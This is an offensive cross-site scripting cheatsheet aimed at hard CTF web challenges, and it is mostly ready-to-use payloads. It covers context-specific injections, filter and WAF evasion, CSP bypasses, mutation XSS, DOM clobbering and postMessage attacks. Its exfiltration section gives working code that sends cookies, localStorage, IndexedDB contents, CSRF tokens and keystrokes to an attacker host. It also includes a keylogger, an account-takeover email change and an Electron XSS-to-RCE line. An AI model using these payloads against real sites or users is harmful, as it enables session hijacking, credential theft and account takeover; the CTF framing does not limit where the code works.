# XSS — Hard CTF Web Cheatsheet

> Cross-Site Scripting in all its forms: Reflected / Stored / DOM / Mutation / Blind / Universal. CTF reality: easy = `<script>alert(1)</script>` in any field. Hard = strict CSP + DOMPurify + sanitized output + bot only visits attacker URL — and you still need to exfil `document.cookie` or `localStorage.flag`. Optimize for **context** + **CSP bypass** + **OOB exfil**.

---

## 0. The CTF mental model (read this first)

Every XSS challenge has 5 walls:

1. **Context wall** — *where* does your input land? (HTML body, attribute, JS string, JS template literal, URL/href, CSS, JSON, SVG). Each context = different payload syntax.
2. **Sanitizer wall** — input filter (regex / allowlist / DOMPurify). Bypass = encoding / mutation / polyglot.
3. **CSP wall** — Content-Security-Policy header. The hardest gate in modern CTFs. Find a gadget (JSONP, sourceful CDN, base-uri inject, nonce reuse, strict-dynamic, dangling markup).
4. **Trigger wall** — does the victim visit? (Reflected = victim URL click; Stored = admin bot views your page; DOM = victim runs JS that you tampered.) Most CTFs ship an **admin bot** that visits your URL — your exploit must fire on bot's session.
5. **Exfil wall** — once JS runs, how do you ship the flag out? (`fetch(attacker)`, `Image.src`, WebSocket, DNS via `<link rel=dns-prefetch>`, navigation, cross-origin postMessage.)

Easy CTF = wall 1 only. Hard CTF = walls 1+3+5 stacked, sometimes with wall 2.

### Signals it's an XSS challenge

- User input appears verbatim in HTML response (search reflection, profile bio, comments).
- Challenge gives you an **admin bot** that visits arbitrary URLs.
- Login + cookie/localStorage with a flag-like value (`flag=HTB{...}`).
- `Content-Security-Policy` header in response (defense indicator → CSP-bypass challenge).
- `Cookie: flag=...; HttpOnly` — flag in HttpOnly cookie. You need a side channel (CSRF / SSRF chain).
- `Cookie: flag=...` *without* `HttpOnly` → straight cookie theft.
- localStorage / sessionStorage usage in JS bundle.
- DOMPurify / sanitizer imported.
- A "preview" feature that renders your input as HTML.

### Identification — quick probes

Send each:

```
">                                    canary
<>                                    canary
<x>                                   tag start
<script>alert(1)</script>             classic
<img src=x onerror=alert(1)>          on-event
"><img src=x onerror=alert(1)>        break-out
';alert(1);//                         JS context
`+alert(1)+`                          template-literal context
${alert(1)}                           template-literal expr
javascript:alert(1)                   URL context
data:text/html,<script>alert(1)</script>   data URL
\\u0027 \\u003c \\u003e               unicode escapes
&#x3c;script&#x3e;                    HTML entities
{{constructor.constructor('alert(1)')()}}  client-side template (Angular)
```

Compare response. Any uneval'd / unencoded reflection of `<`, `>`, `"`, `'`, ` `, `=` → injectable.

---

## 1. XSS taxonomy

### 1.1 Reflected

Input in URL → reflected in response. Victim clicks crafted URL → fires.

```
GET /search?q=<script>alert(1)</script>
```

CTF: ship URL to admin bot.

### 1.2 Stored

Input persisted (DB / file). Anyone viewing page → fires. CTF: post to bio/comment, wait for admin bot view → cookie exfil.

### 1.3 DOM-based

No server reflection. Client JS reads from `location.hash` / `location.search` / `document.referrer` / `window.name` / `postMessage` / localStorage → unsafe write to DOM.

```javascript
document.body.innerHTML = location.hash.slice(1);   // sink
eval(location.search.slice(3));                     // sink
document.write(decodeURIComponent(location.hash));
```

Trigger: craft URL with payload in fragment → victim visits.

### 1.4 Mutation (mXSS)

Browser re-parses sanitized HTML differently than the sanitizer expected. Classic: `<img src="x` inside `<noscript>` parsed-then-unwrapped → break-out.

DOMPurify CVE-2024-45801, CVE-2024-47875: SVG `<style>` mutation, MathML mutation, comment-context mutation.

### 1.5 Blind XSS

Payload fires in a different user's context (admin panel, support ticket viewer, log viewer) that you don't see. Detection: OOB callback (xsshunter / Burp Collab).

### 1.6 Self-XSS

XSS only on attacker's own session (e.g., own profile rendering). Useless alone — chain with CSRF / login-CSRF / clickjacking → admin-context exec.

### 1.7 Universal XSS (uXSS)

Bug in the browser itself (rare in CTF; appears as "browser exploitation" challenges in advanced events).

---

## 2. Context-aware payloads

### 2.1 HTML body (between tags)

Easiest. Most filters block this; if it works, you're done.

```html
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>
<body onpageshow=alert(1)>
<marquee onstart=alert(1)>
<input autofocus onfocus=alert(1)>
<input onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<video><source onerror=alert(1)></video>
<audio src=x onerror=alert(1)>
<form><button formaction=javascript:alert(1)>X</button>
<isindex action=javascript:alert(1) type=submit value=X>
<keygen autofocus onfocus=alert(1)>
```

### 2.2 HTML attribute (escape from)

Input lands inside `<input value="<HERE>">`. Goal: break out + insert handler.

#### Double-quoted

```html
"><script>alert(1)</script>
"><img src=x onerror=alert(1)>
" onfocus=alert(1) autofocus x="
" onmouseover=alert(1) x="
```

#### Single-quoted

```html
'><script>alert(1)</script>
' onfocus=alert(1) autofocus x='
```

#### Unquoted

```html
<input value=USER>           ← inject
onmouseover=alert(1)
//x onmouseover=alert(1)
x onmouseover=alert(1)//
```

#### Quote filtered — stay in attribute

```html
" autofocus onfocus=alert`1` "
```

(Backticks are valid JS function-call invocation.)

### 2.3 JavaScript context — inside `<script>`

#### Inside string `var x = "USER";`

```
"; alert(1); //
"; alert(1); var y = "
"-alert(1)-"
"%2balert(1)%2b"
```

#### Inside template literal `var x = \`USER\``

```
${alert(1)}
${alert`1`}
${{constructor:{constructor:{call:alert.bind(null,1)}}}.constructor.constructor`alert(1)`()}
```

#### Inside JS expression context

```
;alert(1);
+alert(1)+
/+alert(1)+/
alert(1)
```

#### Out of script context — escape closing tag

```
</script><script>alert(1)</script>
</script><svg onload=alert(1)>
</ScRiPt><img src=x onerror=alert(1)>
```

(HTML parser ends script tag on `</script>` regardless of nesting in JS strings.)

### 2.4 URL / href / src context

Input lands in `<a href="USER">` or `<iframe src="USER">`.

```
javascript:alert(1)
javascript:alert%281%29
javascript&#58;alert(1)
java%0ascript:alert(1)
java%0dscript:alert(1)
java%09script:alert(1)
JavaScript:alert(1)
JAVASCRIPT:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIG9ubG9hZD0iYWxlcnQoMSkiPjwvc3ZnPg==
vbscript:msgbox(1)              (IE only — legacy)
```

CSP often blocks `javascript:` URIs via `script-src` *only* — `<a href="javascript:">` requires user click anyway. For `<iframe src="javascript:">`, CSP `frame-src` may apply.

### 2.5 CSS context

Input in `<style>USER</style>` or `style="USER"`.

```css
}*{background:url(javascript:alert(1))}                    /* IE legacy */
expression(alert(1))                                        /* IE legacy */
behavior:url(#default#userdata);                            /* IE legacy */
```

Modern: CSS injection rarely → JS exec. But CSS injection → **data exfil** (selectors with `background:url(http://atk?byte=X)`):

```css
input[value^=H]{background:url(http://atk/?byte=H)}
input[value^=HT]{background:url(http://atk/?byte=HT)}
...
```

Walks one byte at a time, exfils via background-image fetch. Cleans up against HttpOnly cookies that are *in form inputs* (CSRF tokens).

### 2.6 JSON context

```
"<script>alert(1)</script>"               in JSON body string → may be safe if Content-Type:application/json
```

XSS via JSON only if browser interprets the response as HTML (Content-Type misconfig). Test:

```
GET /api/user?callback=<script>alert(1)</script>   (JSONP-style)
```

### 2.7 SVG context

SVG is HTML-equivalent for XSS purposes:

```svg
<svg onload=alert(1)>
<svg><script>alert(1)</script></svg>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x to=1>
<svg><discard onbegin=alert(1)>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>
```

Useful when SVG upload is allowed → `<img src=user.svg>` loads with script enabled in some contexts.

### 2.8 XML / MathML context

```xml
<math><mtext><script>alert(1)</script></mtext></math>
<math><maction xlink:href="javascript:alert(1)">click</maction></math>
<math><annotation-xml encoding="application/xhtml+xml"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src=javascript:alert(1)></iframe></body></annotation-xml></math>
```

mXSS gold (foreign-content parsing).

---

## 3. Event handler arsenal

Pick by context. Best for filter-bypass (when `script`/`svg` blocked):

| Tag/Attr                 | Trigger                                       |
|--------------------------|-----------------------------------------------|
| `onload`                 | body/img/svg load                             |
| `onerror`                | img/script/audio load fail                    |
| `onmouseover`            | hover                                         |
| `onclick`                | click                                         |
| `onfocus` + autofocus    | element receives focus                        |
| `onblur`                 | element loses focus                          |
| `onkeydown`/`onkeyup`    | key press                                     |
| `oninput`                | text input                                    |
| `onsubmit`               | form submit                                   |
| `onreset`                | form reset                                    |
| `onchange`               | input value change                            |
| `oncopy`/`oncut`/`onpaste`| clipboard                                    |
| `onbeforeunload`         | navigation away                               |
| `onhashchange`           | URL fragment change                           |
| `onpopstate`             | history navigation                            |
| `onscroll`               | scroll                                        |
| `ontoggle` (`<details>`) | open/close                                    |
| `onpageshow`/`onpagehide`| page show                                     |
| `onresize`               | window resize                                 |
| `onanimationstart`/`onanimationend`/`onanimationiteration` | CSS animation fires |
| `ontransitionend`        | CSS transition end                            |
| `onbegin`/`onend`/`onrepeat` (SVG animate/set) | SVG SMIL              |
| `onpointerover`/`onpointerdown` | pointer                                |
| `oncuechange` (`<track>`)| video subtitle                                |
| `onwheel`                | scroll wheel                                  |
| `onsearch` (input type=search) | search                                  |

Auto-fire (no user interaction) winners:
- `<svg onload>`
- `<body onload>`
- `<img src=x onerror>`
- `<input autofocus onfocus>`
- `<style>@keyframes x{}div{animation:x 1s}</style><div onanimationstart=...>`
- `<details open ontoggle>`
- `<marquee onstart>`
- `<audio src=x onerror>`
- `<video><source onerror></video>`

---

## 4. Filter / WAF bypass arsenal

### 4.1 Tag blocked

```
<x:script>alert(1)</x:script>                  (namespaced)
<svg/onload=alert(1)>                          (slash separator)
<svg<onload=alert(1)>                          (older browsers)
<script\x20type="text/javascript">alert(1)</script>
<script\x09type="text/javascript">alert(1)</script>
<scr<script>ipt>                               (nesting)
<%73cript>                                     (URL encoded)
&lt;script&gt;                                  (encoded — only if filter decodes after check)
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<plaintext>                                     (eats rest as plaintext — DoS-ish)
```

### 4.2 Keyword blocked (`alert`, `script`, `onerror`)

```
alert(1)                                  → alert(1)  (Unicode escape in JS context)
ale\\u0072t(1)                                 → alert(1)
top['alert'](1)
window['ale'+'rt'](1)
self['alert'](1)
this['ale'+'rt'](1)
[].constructor.constructor('alert(1)')()
top['ale\x72t'](1)
Function('alert(1)')()
top[(/aler/+/t/+/y/).source.slice(0,5)](1)
top.eval('alert(1)')
setTimeout('alert(1)',0)
[][[]]+''                                       (gadget for letter extraction)
```

### 4.3 Parens blocked

```
alert`1`                                       (template literal)
onerror=alert;throw 1                          (throw triggers handler with argument)
{onerror=alert};throw 1
window.onerror=alert;throw 'pwned'
document.location='javascript:alert\x281\x29'  (encoded paren)
location='javascript:alert%281%29'
setTimeout`alert\x281\x29`
[1].find(alert)
[1].map(alert)
```

### 4.4 Quotes blocked

```
alert(/xss/.source)
alert(String.fromCharCode(88,83,83))
alert(`xss`)                                    (backticks)
onerror=alert;throw 1337
onclick=alert(1)                                (no quotes around handler)
```

### 4.5 Spaces blocked

```
<svg/onload=alert(1)>
<svg\onload=alert(1)>                          (older)
<svg\x09onload=alert(1)>                        (tab)
<svg\x0aonload=alert(1)>                        (LF)
<svg\x0conload=alert(1)>                        (FF)
<svg\x0donload=alert(1)>                        (CR)
<img/src=x/onerror=alert(1)>
```

### 4.6 Forward-slash blocked

```
<svg\x0aonload=alert(1)>
<img src='x'onerror='alert(1)'>
<svg\x09onload=alert(1)>
```

### 4.7 Equal sign blocked

```
<svg onload\x09=\x09alert(1)>
<svg onload\x20=\x20alert(1)>
<svg/onload\x0a=\x0aalert(1)>
```

### 4.8 Specific keyword like `javascript:` blocked

```
java\x09script:alert(1)                        (tab)
java\x0ascript:alert(1)                         (newline)
java\x0dscript:alert(1)                         (CR)
ja&Tab;vascript:alert(1)                        (entity tab)
&#x6A;avascript:alert(1)                        (hex entity)
&#106;avascript:alert(1)                        (decimal)
java&#x0009;script:alert(1)                     (entity tab)
javascript:%0aalert(1)
javascript&colon;alert(1)
JavaScript:alert(1)                             (case)
```

### 4.9 Comment splitting

```
<scr<!---->ipt>alert(1)</scr<!---->ipt>
<scrip<X>t>alert(1)</scrip<X>t>
<scrip\x00t>                                    (NULL)
```

(Most modern parsers reject; older / non-standard apps still vulnerable.)

### 4.10 Entity encoding

```
&lt;script&gt;alert(1)&lt;/script&gt;           (if filter decodes after check)
&#60;script&#62;alert(1)&#60;/script&#62;
&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;
&#X3C;script&#X3E;alert(1)&#X3C;/script&#X3E;
&#0000060;script&#0000062;                       (long form)
```

### 4.11 Polyglots — single payload that fires in many contexts

**The famous polyglot:**

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

Works inside `href`, `style`, `title`, `textarea`, `script`, and as a fresh HTML payload.

**Mini polyglot:**

```
"-confirm(1)-"     (string context)
'-confirm(1)-'     (single-quote)
'><img src=x onerror=confirm(1)>
```

### 4.12 Double-encoding

```
%253Cscript%253E                                (→ %3C... → <script>)
%2522%2520onfocus%253Dalert(1)%2520autofocus%2522
```

For paths that decode twice.

### 4.13 Charset confusion (UTF-7)

Legacy: setting `Content-Type: text/html; charset=UTF-7` lets `+ADw-script+AD4-` execute. Only old IE.

### 4.14 Mixed case

```
<ScRiPt>aLeRt(1)</sCrIpT>
<sCrIpT>alert(1)</ScRiPt>
```

---

## 5. CSP bypass — the modern CTF mountain ⭐⭐⭐

The Content-Security-Policy header defines what JS/resources can load.

### 5.1 Parse it first

```
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-abc' https://cdnjs.cloudflare.com
```

Inspect:
- `script-src`: where JS can come from.
- `'unsafe-inline'`: allows inline `<script>` and event handlers.
- `'unsafe-eval'`: allows eval/setTimeout-string/Function.
- `'nonce-XXX'`: only `<script nonce="XXX">` runs.
- `'strict-dynamic'`: nonced scripts can load other scripts.
- `'self'`: same-origin scripts.
- Allowed CDNs / domains.
- `base-uri`: controls `<base>` element.
- `object-src`: plugins.
- `frame-ancestors`: clickjacking.

### 5.2 Common bypasses by directive

| Policy fragment                                      | Bypass                                                            |
|------------------------------------------------------|-------------------------------------------------------------------|
| `script-src 'self'` (only allowlists same-origin)    | Find a JSONP endpoint / file upload / .js endpoint reflecting input |
| `script-src 'unsafe-inline'`                         | Done — inline `<script>` fires                                    |
| `script-src 'nonce-XYZ'`                             | Reuse nonce (it's in the page); inject `<script nonce="XYZ">`; OR inject `<base href="//attacker/">` to redirect script-src |
| `script-src 'strict-dynamic' 'nonce-XYZ'`            | Hijack a nonced script (DOM clobbering its src); base-uri injection |
| `script-src https://cdnjs.cloudflare.com`            | Find a JSONP gadget on cdnjs (AngularJS old versions, AnglularJS-csp gadget); load `angular.js` → CSTI |
| `script-src https://www.google.com`                  | Google Closure JSONP-like gadgets                                 |
| `script-src https://www.googletagmanager.com`        | GTM allows arbitrary script execution via templates              |
| `script-src 'none'`                                  | No JS — exfil via `<meta>` redirect / dangling markup / CSS       |
| missing `base-uri`                                   | Inject `<base href="//attacker/">` to redirect all relative URLs  |
| missing `object-src`                                 | `<object>`/`<embed>` execute JS (legacy)                          |
| missing `frame-src 'self'`                           | Frame attacker content; postMessage exec                          |
| `style-src 'unsafe-inline'`                          | CSS data exfil (§2.5)                                             |
| missing `form-action`                                | Form CSRF + data exfil                                            |

### 5.3 JSONP gadgets

JSONP endpoints return JS like `cb({data:...})` where `cb` is your callback param. They're literal JavaScript → bypass `script-src` if the host is allowlisted.

Famous JSONP gadgets:
- `https://www.google.com/complete/search?client=youtube&jsonp=alert(1)//`
- `https://accounts.google.com/o/oauth2/revoke?callback=alert(1)`
- `https://fonts.googleapis.com/css?family=Roboto&callback=alert(1)`     (depending)

Search **JSONPbusters** (PortSwigger) catalog.

### 5.4 AngularJS CSTI bypass

If allowlisted CDN has AngularJS, load it + use Angular CSTI:

```html
<script src="https://allowlisted.cdn.com/angular.js"></script>
<div ng-app>
  {{constructor.constructor('alert(1)')()}}
</div>
```

`script-src 'self' cdnjs.cloudflare.com` → load `cdnjs.cloudflare.com/.../angular.min.js` → CSTI runs as inline expressions → bypass.

### 5.5 Base-uri injection

When CSP has `script-src 'nonce-XYZ' 'strict-dynamic'` and no `base-uri`:

```html
<base href="//attacker.com/">
<!-- now any <script src="relative-path"> loads from attacker.com -->
```

The legit nonced script `<script nonce=XYZ src="/app.js">` becomes `https://attacker.com/app.js` → attacker controls JS.

### 5.6 Dangling markup data exfil (no JS exec at all)

When you can inject HTML but NOT execute JS:

```html
<img src="//attacker.com/?
```

(Note unclosed quote.) Everything after, up to the next `"`, becomes the URL → exfil to attacker. Works against CSP-`'none'` because no JS runs — just an image load.

```html
<base href="//attacker.com/">
<form action="//attacker.com/log">
  <button>X</button>
<!-- existing form gets retargeted -->
```

Or:

```html
<meta http-equiv="refresh" content="0;url=//attacker.com/?leak=
```

### 5.7 SVG-use href bypass

`<svg><use href="//attacker.com/x.svg#x">` may load + exec SVG with scripts. CSP `img-src` doesn't cover `<use>` → bypass.

### 5.8 Hash-based whitelisting

```
script-src 'sha256-X'
```

Only the script whose body sha256 = X runs. Bypass: find a script-with-allowed-hash that also runs your controllable input (rare).

### 5.9 Trusted Types

Modern Chrome+ CSP `require-trusted-types-for 'script'` + `trusted-types policyName`. Bypass:
- Find existing Trusted-Types policy that's reachable.
- DOM clobbering to satisfy policy.
- Use a sink that doesn't require Trusted Types (`location.href`).

### 5.10 CSP via `<meta>` injection

If you can inject `<meta http-equiv="Content-Security-Policy" content="...">` BEFORE existing scripts → override CSP. Some servers parse only HTTP header CSP and ignore meta; some respect meta. Order matters: meta has effect from where it's inserted onward.

### 5.11 Report-only CSP

```
Content-Security-Policy-Report-Only: ...
```

DOESN'T BLOCK — just reports violations. CTF tip: if you see "Report-Only", treat CSP as non-existent.

---

## 6. DOM XSS sinks & sources

Sources (where untrusted data enters):

```
location.href
location.search
location.hash
location.pathname
document.URL
document.documentURI
document.referrer
window.name
document.cookie
postMessage data
localStorage / sessionStorage
WebSocket onmessage
fetch().then(r=>r.text())
```

Sinks (where unsafe assignment runs JS):

```
eval()
Function()
setTimeout(string, ...)
setInterval(string, ...)
document.write()
document.writeln()
innerHTML
outerHTML
insertAdjacentHTML()
location = ...
location.href = ...
location.replace()
location.assign()
window.open()
$.html()                  (jQuery)
$().html()
$().append/prepend/before/after()
$().wrap/wrapInner/wrapAll()
$().replaceWith()
elem.src = 'javascript:...'
elem.href = 'javascript:...'
elem.action = 'javascript:...'
elem.formaction = 'javascript:...'
script.src = '...'
script.text = '...'
script.textContent = '...'
script.innerText = '...'
HTMLScriptElement.text = '...'
Element.setAttribute('on*', '...')
new Worker('javascript:...')
new SharedWorker(...)
navigator.serviceWorker.register(...)
```

### 6.1 DOM XSS in URL fragment (most common)

```javascript
document.getElementById('out').innerHTML = location.hash.slice(1);
```

```
https://target.com/page#<img src=x onerror=alert(1)>
```

Fragment not sent server-side → no logs → blind to server-side WAF.

### 6.2 postMessage DOM XSS

```javascript
window.addEventListener('message', e => {
  document.body.innerHTML = e.data;   // no origin check + unsafe sink
});
```

Cross-origin attacker:

```javascript
victim_window.postMessage('<img src=x onerror=fetch("http://atk/?c="+document.cookie)>', '*');
```

### 6.3 DOM XSS via `window.name`

```javascript
document.body.innerHTML = window.name;
```

Attacker page sets `name` then navigates to target:

```javascript
const w = window.open('', 'evil_payload<img src=x onerror=...>');
w.location = 'https://target.com/page';
```

### 6.4 DOM XSS via localStorage / sessionStorage

App reads from localStorage, sinks via innerHTML. If you can prime localStorage (separate self-XSS / open redirect) → persistent DOM XSS.

### 6.5 DOM XSS via URL parser quirk

Older code:

```javascript
var redirect = new URL(location.href).searchParams.get('url');
location = redirect;
```

```
?url=javascript:alert(1)
```

### 6.6 Tools

- **Burp DOM Invader** (in Burp Browser) — auto-finds DOM XSS sinks/sources.
- **PortSwigger DOM XSS labs**.

---

## 7. Mutation XSS (mXSS)

The browser re-parses sanitized HTML differently than the sanitizer expected. Hidden contexts emerge.

### 7.1 Foreign-content mutation

```
<svg><b><style><a id="</style><img src=x onerror=alert(1)>">
```

Browser exits SVG foreign content → `<style>` becomes HTML style, contents emerge as elements.

### 7.2 Template / noscript mutation

```
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

`<noscript>` content treated as text by parser-without-JS but as HTML when reflected with JS on. DOMPurify historically missed this.

### 7.3 Form element re-parenting

```
<form><math><mtext></form><form><mglyph><style></math><img src=x onerror=alert(1)>
```

Math/SVG inside `<form>` re-parents — sanitizer trips.

### 7.4 DOMPurify CVE list (historical bypasses)

Read DOMPurify CHANGELOG; each version fixes a mutation bug:
- CVE-2021-26543: nesting via `iframe srcdoc` + `noscript`.
- CVE-2022-35266: foreign content style.
- CVE-2024-45801: SVG namespace confusion.
- CVE-2024-47875: HTML/SVG namespace re-parse.

For older versions, mutation payloads still work.

### 7.5 Sanitizer testing checklist

```html
<svg><style>...</style></svg>
<math><mtext>...</mtext></math>
<iframe srcdoc="<script>alert(1)</script>">
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<a href="data:text/html,<script>alert(1)</script>">
<form id=x><input name=attributes><input name=lastChild><input name=children>
```

Last one = DOM clobbering (§8).

---

## 8. DOM clobbering ⭐⭐

When JS reads a DOM property assuming it's safe, but an HTML element with the same name overrides it.

### 8.1 Classic global pollution

```html
<a id=foo></a>
<a id=foo></a>
```

`window.foo` becomes an `HTMLCollection` of those anchors. If a script does `if (foo) { use(foo); }`, you've polluted it.

```html
<form id=user><input id=email value=admin>
```

Now `user.email` (in inline JS) === the input element. `user.email.value` === `'admin'`. If script does `eval(user.email)` → run input value.

### 8.2 Clobbering known global vars

```html
<img name=cookie>
```

`window.cookie` is now an img element. If code does `document.cookie = window.cookie` (or similar mistake) → unexpected.

### 8.3 Bypass DOMPurify's allowlist via clobbering

DOMPurify has `_isClobbered` check. Bypass via nested form + named input chains.

### 8.4 Recent example

```html
<form id=defaultView><input id=document name=x>
```

Clobbers `window.defaultView.document`. If a script does `defaultView.document.write(...)`, your control.

### 8.5 Practical attack

```html
<a id=config href="https://atk.com/cfg.js"></a>
```

Now `config.href` === `"https://atk.com/cfg.js"`. If script does `script.src = config.href` → load attacker's script.

---

## 9. PostMessage XSS

`window.addEventListener('message', handler)` — handler receives data from any origin (unless validated).

### 9.1 Detection

In browser console on target:

```javascript
window.addEventListener('message', e => console.log('received:', e.data, 'from:', e.origin));
```

Wait/interact, watch for postMessage listeners. Find one that processes data unsafely.

### 9.2 Exploitation

Embed target in iframe:

```html
<iframe src="https://target.com/page" id=t></iframe>
<script>
setTimeout(() => {
  t.contentWindow.postMessage('<img src=x onerror=fetch("http://atk/?c="+document.cookie)>', '*');
}, 2000);
</script>
```

### 9.3 Origin-check bypass

Common mistakes:

```javascript
if (e.origin.includes('target.com')) ...        // attacker-target.com bypass
if (e.origin.startsWith('https://target.com')) ... // https://target.com.atk.com
if (e.origin === 'https://target.com') ...      // strict, OK
```

### 9.4 No origin check at all

`e.data` consumed without `e.origin` check → cross-origin XSS via postMessage.

### 9.5 Tools

- **Burp postMessage Tracker** extension.
- **DOM Invader** in Burp Browser detects.

---

## 10. Sanitizer bypasses (DOMPurify / sanitize-html / etc.)

### 10.1 DOMPurify

Modern versions are very strong. Bypasses are CVE-tracked. When facing DOMPurify, identify version:

```javascript
DOMPurify.version    // in console
```

Match against CVE list. If pinned to old version → use that CVE's payload.

### 10.2 sanitize-html (Node)

Many CVEs around attribute-encoding edge cases.

### 10.3 bleach (Python)

Used in Django/Flask. Version-specific bypass.

### 10.4 Sanitize-Anything mantras

- Try foreign content (`<svg>`, `<math>`).
- Try noscript / template / iframe-srcdoc.
- Try DOM clobbering.
- Try mutation in nested namespace.
- Try unusual encodings.
- Try `<a href>` with various JS-URL forms.

### 10.5 Markdown → HTML pipeline

Markdown parsers (marked, markdown-it) → HTML → sanitizer. Bypass via:

- Raw HTML in markdown (`<img onerror>` directly).
- Link with JS URL (`[x](javascript:alert(1))`).
- Image with JS URL (`![](javascript:alert(1))`).
- HTML comments.
- Footnote / definition tricks.

---

## 11. Framework-specific XSS

### 11.1 React

- `dangerouslySetInnerHTML={{__html: userInput}}` — direct XSS.
- `<a href={userInput}>` allows `javascript:` URIs (warning since React 16.9 but still works).
- `ref` callbacks receiving controlled data → DOM sinks.
- `eval`-like prop names.

### 11.2 Angular CSTI ⭐⭐⭐

AngularJS (1.x) had template injection in expressions:

```
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
```

Modern Angular: `[innerHTML]="userInput"` with no `DomSanitizer.bypassSecurityTrustHtml` → safe by default. With `bypassSecurityTrustHtml` → XSS.

### 11.3 Vue CSTI

Vue mustache `{{ userInput }}` is safe (text). `v-html` is XSS sink:

```html
<div v-html="userInput"></div>
```

### 11.4 jQuery

```javascript
$(userInput)               // if userInput starts with '<', parses as HTML → XSS
$('#' + userInput).html()  // depends
```

jQuery selector context:

```
"<img src=x onerror=alert(1)>"
```

### 11.5 Next.js SSR

`getServerSideProps` returning string interpolated unsafely + `dangerouslySetInnerHTML`. Server-side reflection then client-side render.

### 11.6 SSR-only XSS

When server prerenders HTML with user input (Next.js / Nuxt / SvelteKit) and the framework escapes default, look for:
- `Html.raw()` / `dangerously*`
- JSON-LD injection (`__html: jsonData`)
- Meta tag interpolation.

---

## 12. SVG / PDF / Other file uploads → XSS

### 12.1 SVG upload + render

```svg
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
  <script>alert(document.domain)</script>
</svg>
```

Upload as `image.svg`. If app serves with `Content-Type: image/svg+xml` and victim opens directly → JS runs in target origin.

If served via `<img src=user.svg>` → scripts don't run (img context). If served via `<embed>` / `<object>` / direct nav → scripts run.

### 12.2 PDF XSS

Modern PDF readers (browser-embedded pdfium) usually safe. Legacy: `app.alert()` JS in PDF.

```
javascript:app.alert(1)        (legacy AcroJS)
```

### 12.3 HTML upload

Self-explanatory. Look for upload endpoints accepting `.html`/`.htm`.

### 12.4 File-extension polyglot

`flag.svg` works in some contexts but `flag.svg.html` may bypass filter.

---

## 13. XSS payload library — exfil

XSS that doesn't ship the flag is wasted. Bot/admin context CTFs require OOB exfil.

### 13.1 Cookie steal

```javascript
fetch('http://atk.com/?c=' + encodeURIComponent(document.cookie));
new Image().src = 'http://atk.com/?c=' + document.cookie;
navigator.sendBeacon('http://atk.com/', document.cookie);
location = 'http://atk.com/?c=' + document.cookie;
```

### 13.2 localStorage steal

```javascript
fetch('http://atk/?l=' + btoa(JSON.stringify(localStorage)));
```

### 13.3 sessionStorage / IndexedDB

Same. For IndexedDB:

```javascript
indexedDB.databases().then(dbs => dbs.forEach(db => {
  const req = indexedDB.open(db.name);
  req.onsuccess = e => {
    const x = e.target.result;
    Array.from(x.objectStoreNames).forEach(s => {
      const tx = x.transaction(s).objectStore(s).getAll();
      tx.onsuccess = r => fetch('http://atk/?d=' + btoa(JSON.stringify(r.target.result)));
    });
  };
}));
```

### 13.4 CSRF token theft

```javascript
fetch('/account').then(r => r.text()).then(t => {
  const tok = t.match(/csrf_token[^"]*"([^"]+)"/)[1];
  fetch('http://atk/?t=' + tok);
});
```

### 13.5 Self-perform admin action with stolen creds

```javascript
fetch('/admin/users', {credentials:'include'}).then(r=>r.text()).then(t=>fetch('http://atk/?p='+btoa(t)));
fetch('/account/change-email', {method:'POST', credentials:'include',
  headers:{'Content-Type':'application/json'},
  body:'{"email":"atk@x.com"}'});
```

### 13.6 Screenshot via canvas

```javascript
html2canvas(document.body).then(c => fetch('http://atk', {method:'POST', body:c.toDataURL()}));
```

### 13.7 Read flag from internal endpoint

When XSS runs on victim's authenticated session:

```javascript
fetch('/internal/flag', {credentials:'include'}).then(r=>r.text()).then(t=>fetch('http://atk?f='+btoa(t)));
```

### 13.8 Keylogger

```javascript
document.addEventListener('keydown', e => {
  fetch('http://atk/?k=' + e.key);
});
```

### 13.9 DNS-based exfil (when HTTP egress blocked)

```javascript
new Image().src = 'http://' + btoa(document.cookie).slice(0,60).replace(/[^a-z0-9]/gi,'') + '.atk.com/';
const link = document.createElement('link');
link.rel = 'dns-prefetch';
link.href = '//' + encodeData(document.cookie) + '.atk.com';
document.head.appendChild(link);
```

### 13.10 WebSocket exfil

```javascript
new WebSocket('wss://atk.com/').onopen = function() {
  this.send(document.cookie);
};
```

---

## 14. XSS to RCE chains

### 14.1 Electron / Tauri / WebView XSS → RCE

Apps using Electron without contextIsolation: XSS → Node API → `require('child_process').exec('calc')`.

```javascript
top.require('child_process').exec('calc');
```

### 14.2 XSS in admin panel that has CSRF for dangerous action

XSS + CSRF to /admin/run-command → RCE.

### 14.3 XSS leaking SSRF endpoint

XSS → fetch internal admin → run command on internal service.

### 14.4 XSS + open redirect chain

XSS lands on attacker-controlled subpath → relative-path resource injection.

---

## 15. Recent hard-CTF XSS archetypes (2023–2026)

1. **Reflected XSS behind DOMPurify v2.x** — use SVG mutation CVE.
2. **Stored XSS in admin-only view** — bot visits comment.
3. **DOM XSS via `location.hash`** → `innerHTML`.
4. **postMessage XSS** with broken `e.origin.includes('target')` check.
5. **CSP `script-src 'nonce-X' 'strict-dynamic'`** bypassed via `<base href>` injection.
6. **CSP allowlists CDN with old AngularJS** → load + CSTI.
7. **Mutation XSS via Markdown → HTML pipeline** with raw `<svg>` allowed.
8. **DOM clobbering** of `defaultView.document` to override.
